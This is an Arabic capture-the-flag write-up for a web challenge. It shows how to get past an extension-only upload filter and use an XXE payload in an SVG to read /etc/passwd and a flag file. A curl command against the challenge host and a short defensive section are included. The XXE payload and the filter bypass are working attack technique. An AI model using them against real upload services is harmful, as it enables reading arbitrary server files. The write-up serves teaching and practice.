# SnapShare — File Upload → XXE

| المعلومة | القيمة |
|---|---|
| **التصنيف** | Web |
| **الصعوبة** | متوسط |
| **النقاط** | 300 |
| **الهدف** | http://18.185.109.103:8005/ |
| **العلم** | `MOI{svg_upl04d_xxe_r34ds_th3_fl4g}` |

## وصف التحدي
SnapShare يحلّل الصور المرفوعة (JPG/PNG/SVG) لعرض بياناتها الوصفية. ملفات **SVG تُمرَّر عبر محلّل XML
دون تعطيل الكيانات الخارجية (External Entities)**. المطلوب: رفع SVG فيه XXE يقرأ ملف العلم من داخل السيرفر.

## الاستطلاع (Recon)
- نموذج الرفع: `POST /analyze` (multipart)، الحقل اسمه `photo`.
- المحلّل يقرأ عنصر `<title>` من الـSVG ويعرضه في جدول النتائج ضمن خلية `meta-title`، ويعرض الأبعاد أيضًا.

## تجاوز الفلتر
رفع ملف بامتداد `.svg` يُرفض برسالة: *"Only PNG, JPG, or GIF images are accepted."*
بالاختبار تبيّن أن **الفلتر يعتمد على امتداد اسم الملف فقط**، لا على المحتوى:

| اسم الملف | المحتوى | النتيجة |
|---|---|---|
| `pic.svg` | SVG | ❌ مرفوض |
| `pic.png` | SVG | ✅ مقبول ويُحلَّل كـXML |
| `pic.jpg` | SVG | ✅ مقبول |
| `pic.gif` | SVG | ✅ مقبول |

إذًا نُسمّي حمولة الـSVG باسم `pic.png` فتمرّ، ومع ذلك تُعالَج كـXML.

## الحمولة (XXE) — الملف [`xxe.svg`](xxe.svg)
```xml
<?xml version="1.0"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///flag.txt">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10">
  <title>&xxe;</title>
</svg>
```
الكيان `&xxe;` يُحَلّ إلى محتوى الملف، وبما أنه داخل `<title>` فإنه يظهر في خانة *Title* بالنتيجة.

## خطوات الحل
```bash
# إثبات القراءة العشوائية للملفات:
curl -s -F "photo=@xxe.svg;filename=pic.png;type=image/png" \
     http://18.185.109.103:8005/analyze

# أو استخدم السكربت الجاهز:
bash solve.sh
```

1. أولًا قرأنا `file:///etc/passwd` للتأكد أن XXE يعمل — ظهر محتوى الملف كاملًا في *Title*
   (ولاحظنا مستخدمًا باسم `appuser`).
2. ثم أشرنا إلى `file:///flag.txt` فظهر العلم مباشرةً.

## العلم
```
MOI{svg_upl04d_xxe_r34ds_th3_fl4g}
```

## ملاحظة دفاعية
- تعطيل الكيانات الخارجية وDTD في محلّل XML
  (مثلًا في Python: `defusedxml`، أو `resolve_entities=False` مع `lxml`).
- التحقق من نوع الملف بمحتواه الحقيقي (magic bytes) لا بامتداده فقط.
- تشغيل الخدمة بصلاحيات محدودة وعزل ملفات النظام الحساسة.
